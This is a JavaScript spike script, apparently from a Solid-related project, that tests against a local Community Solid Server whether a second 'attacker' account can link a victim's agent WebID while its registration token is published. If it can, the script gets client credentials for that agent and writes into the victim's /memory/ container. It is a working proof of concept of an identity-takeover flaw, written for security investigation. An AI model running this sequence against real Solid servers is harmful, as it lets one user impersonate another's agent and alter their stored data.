// Spike 8 (#70, specification 1.3): the registration token of CSS is stored per WebID, not
// per account. Can a second account link an agent WebID of the first while the token is in
// the agent document, and then sign in as that agent? And does the token step happen at all
// when the account created the Pod (file-based config, as in `npm run solid`)?
//
// Run: npx community-solid-server -p 3200 -b http://localhost:3200/ [-c @css:config/file.json -f <dir>]
//      node spike8.mjs
import { randomUUID } from 'node:crypto';

const BASE = 'http://localhost:3200';
const RUN = Date.now().toString(36);
const j = (r) => r.json();
let ok = 0, all = 0;
const check = (label, got, want) => {
  all++; if (got === want) ok++;
  console.log(`${got === want ? 'ok  ' : 'FAIL'} ${label}: ${got}${got === want ? '' : ` (expected ${want})`}`);
};

async function account(pod) {
  const i0 = await j(await fetch(`${BASE}/.account/`));
  const { authorization } = await j(await fetch(i0.controls.account.create, { method: 'POST' }));
  const h = { authorization: `CSS-Account-Token ${authorization}` };
  const hj = { ...h, 'content-type': 'application/json' };
  const c = (await j(await fetch(`${BASE}/.account/`, { headers: h }))).controls;
  await fetch(c.password.create, { method: 'POST', headers: hj,
    body: JSON.stringify({ email: `${pod}@example.org`, password: randomUUID() }) });
  if (pod) await fetch(c.account.pod, { method: 'POST', headers: hj, body: JSON.stringify({ name: pod }) });
  return { c, hj };
}
const link = (a, webId) =>
  fetch(a.c.account.webId, { method: 'POST', headers: a.hj, body: JSON.stringify({ webId }) });
const cc = async (a, webId) => j(await fetch(a.c.account.clientCredentials, { method: 'POST', headers: a.hj,
  body: JSON.stringify({ name: randomUUID(), webId }) }));
async function token({ id, secret }) {
  const basic = Buffer.from(`${encodeURIComponent(id)}:${encodeURIComponent(secret)}`).toString('base64');
  const t = await j(await fetch(`${BASE}/.oidc/token`, { method: 'POST',
    headers: { authorization: `Basic ${basic}`, 'content-type': 'application/x-www-form-urlencoded' },
    body: 'grant_type=client_credentials&scope=webid' }));
  return t.access_token ? { authorization: `${t.token_type} ${t.access_token}` } : null;
}

const POD = `victim-${RUN}`;
const person = `${BASE}/${POD}/profile/card#me`;
const agentId = `${BASE}/${POD}/agents/default#id`;
const victim = await account(POD);
const attacker = await account(`attacker-${RUN}`);
const me = await token(await cc(victim, person));
const put = (url, body) => fetch(url, { method: 'PUT', headers: { ...me, 'content-type': 'text/turtle' }, body });
await put(`${BASE}/${POD}/agents/`, '');
await put(`${BASE}/${POD}/agents/.acl`, `@prefix acl: <http://www.w3.org/ns/auth/acl#> . @prefix foaf: <http://xmlns.com/foaf/0.1/> .
<#o> a acl:Authorization ; acl:agent <${person}> ; acl:accessTo <./> ; acl:default <./> ; acl:mode acl:Read, acl:Write, acl:Control .
<#p> a acl:Authorization ; acl:agentClass foaf:Agent ; acl:accessTo <./> ; acl:default <./> ; acl:mode acl:Read .`);
const doc = (extra = '') => `<${agentId}> a <http://www.w3.org/ns/prov#SoftwareAgent> ;
  <http://www.w3.org/ns/prov#actedOnBehalfOf> <${person}> ;
  <http://www.w3.org/ns/solid/terms#oidcIssuer> <${BASE}/> ${extra}.`;
await put(agentId.split('#')[0], doc());
await put(`${BASE}/${POD}/memory/`, '');
await put(`${BASE}/${POD}/memory/.acl`, `@prefix acl: <http://www.w3.org/ns/auth/acl#> .
<#o> a acl:Authorization ; acl:agent <${person}> ; acl:accessTo <./> ; acl:default <./> ; acl:mode acl:Read, acl:Write, acl:Control .
<#a> a acl:Authorization ; acl:agent <${agentId}> ; acl:accessTo <./> ; acl:default <./> ; acl:mode acl:Read, acl:Write .`);

// (a) Does the owner's own account need the token at all?
const first = await link(victim, agentId);
const msg = first.ok ? '' : (await j(first)).message;
console.log(`info owner account, first link: ${first.status}${first.ok ? ' (no proof needed)' : ''}`);
const tok = msg.match(/oidcIssuerRegistrationToken> "([^"]+)"/)?.[1];

if (tok) {
  // (b) The attacker asks for the same WebID: same token?
  const aMsg = (await j(await link(attacker, agentId))).message || '';
  check('attacker is told the same token', aMsg.includes(tok), true);
  // The owner writes the token; the attacker links first.
  await put(agentId.split('#')[0], doc(`; <http://www.w3.org/ns/solid/terms#oidcIssuerRegistrationToken> "${tok}" `));
  const stolen = await link(attacker, agentId);
  console.log(`info attacker links while the token is in the document: ${stolen.status}`);
  const owner = await link(victim, agentId);
  console.log(`info owner links afterwards: ${owner.status}`);
  await put(agentId.split('#')[0], doc());
  if (stolen.ok) {
    const t = await token(await cc(attacker, agentId));
    const r = t ? await fetch(`${BASE}/${POD}/memory/x.txt`, { method: 'PUT', headers: { ...t, 'content-type': 'text/plain' }, body: 'x' }) : null;
    console.log(`info attacker writes into the victim's /memory/ as the agent: ${r ? r.status : 'no token'}`);
  }
}
console.log(`${ok} of ${all} checks`);
